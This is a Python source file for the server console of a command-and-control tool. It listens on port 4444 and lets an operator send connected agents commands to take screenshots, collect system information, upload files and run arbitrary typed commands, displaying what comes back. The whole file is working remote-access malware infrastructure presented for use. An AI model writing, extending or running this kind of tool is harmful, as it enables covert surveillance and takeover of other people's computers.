import socket
import sys
import time
import threading
from tqdm import tqdm
from datetime import datetime
import json
import os

RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
BLUE = "\033[94m"
CYAN = "\033[96m"
MAGENTA = "\033[95m"
RESET = "\033[0m"

def type_text(text, delay=0.08):
    for char in text:
        sys.stdout.write(char)
        sys.stdout.flush()
        time.sleep(delay)

def start_server(host, port):
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((host, port))
    server.listen()
    type_text(f"{YELLOW}    This agent connects to the Command & Control server.\n")
    type_text(f"    Use '--help' on the C2 console to view available switches.{RESET}\n")
    print(f"\n{'':>60}", end="") ; type_text(f"{RED}Version 1.0{RESET}\n")
    type_text(f"{CYAN}[+] Listening on {GREEN}{host} : {port}{RESET}\n")

    return server

def hedler_client(client_socket, client_address):
    while True:
        command = input(f"{MAGENTA}C2 >> {RESET}")
        if command == "--help":
            options = {
            "--help": "Display this help menu",
            "--screenshot": "Capture remote screen",
            "--information": "Retrieve target OS info",
            "--file": "Upload file to remote host",
            }
            print(f"\n{CYAN}Available Commands:{RESET}")
            for opt, desc in options.items():
                print(f"  {YELLOW}{opt:<20}{RESET} → {desc}")
            continue   

        elif command == "--screenshot":
            client_socket.send("SCSHOT".encode())
        elif command == "--information":
            client_socket.send("infosystem".encode())
        elif command == "--file":
            client_socket.send("uploadfile".encode())
            filepath = input(f"{BLUE}[?]{RESET} Enter local file path: ")
            filename = input(f"{BLUE}[?]{RESET} Enter destination filename: ")
            client_socket.send(filename.encode())
            size = os.path.getsize(filepath)
            client_socket.send(str(size).encode())
            try:
                with open(filepath, 'rb') as file: 
                    while True:
                        f = file.read(1024)
                        if not f:
                            print(f"{GREEN}[✓] File upload completed.{RESET}")
                            break
                        client_socket.send(f)
            except FileNotFoundError:
                print(f"{RED}[✗] File not found.{RESET}")
            except Exception as e:
                print(f"{RED}[!] Error while sending file:\n    {e}{RESET}")
            continue
        else:
            client_socket.send(command.encode())
        
        result_ready.clear()
        result_ready.wait()
        

def handle_receive(client_socket, client_address):
    while True:
        m = client_socket.recv(2048)
        result = m.decode()
        if result == "screenshot":
            now = datetime.now()
            scrtime = now.strftime("%Y-%m-%d_%H-%M-%S")
            scrname = f"{scrtime}.png"
            data_len_bytes = client_socket.recv(8)
            data_len = int.from_bytes(data_len_bytes, 'big')
            print(f"{CYAN}[↓] Receiving screenshot ({data_len} bytes)...{RESET}")
            received = b''
            with tqdm(total=data_len, unit='B', unit_scale=True, desc="Downloading") as pbar:
                while len(received) < data_len:
                    chunk = client_socket.recv(4096)
                    if not chunk:
                        break
                    received += chunk
                    pbar.update(len(chunk))

            with open(f"{scrname}", 'wb') as f:
                f.write(received)

            print(f"{GREEN}[✓] Screenshot saved as: {YELLOW}{scrname}{RESET}")
        
        elif result == "info":
            data_len_byte = client_socket.recv(8) 
            data_ln = int.from_bytes(data_len_byte, 'big')
            dat = b''
            while len(dat) < data_ln:
                chunk = client_socket.recv(4096)
                if not chunk:
                    break
                dat += chunk
                continue   
            try:
                info = json.loads(dat.decode())                
                print(f"\n{CYAN}[ℹ] System Information Retrieved:{RESET}")
                for key, value in info.items():
                    print(f"   {MAGENTA}{key:<15}{RESET}: {YELLOW}{value}{RESET}")
            except json.JSONDecodeError:
                print(f"{RED}[!] Failed to parse system information.{RESET}")
 
        else:
            print(f"\n{GREEN}[Result from {client_address}]{RESET}\n{YELLOW}{result}{RESET}")
        
        result_ready.set()


def help():
    options = {
        "--help": "Display this help menu",
        "--screenshot": "Capture remote screen",
        "--information": "Retrieve target OS info",
        "--file": "Upload file to remote host",
    }
    print(f"\n{CYAN}Available Commands:{RESET}")
    for opt, desc in options.items():
        print(f"  {YELLOW}{opt:<20}{RESET} → {desc}")


result_ready = threading.Event()


def main():
    host = "0.0.0.0"
    port = 4444
    server = start_server(host, port)
    while True:
        client_socket, client_address = server.accept()
        print(f"{GREEN}[+] Connection established: {YELLOW}{client_address}{RESET}")
        thread1 = threading.Thread(target=hedler_client, args=(client_socket, client_address), daemon=True)
        thread1.start()
        thread2 = threading.Thread(target=handle_receive, args=(client_socket, client_address), daemon=True)
        thread2.start()


if __name__ == "__main__":
    main()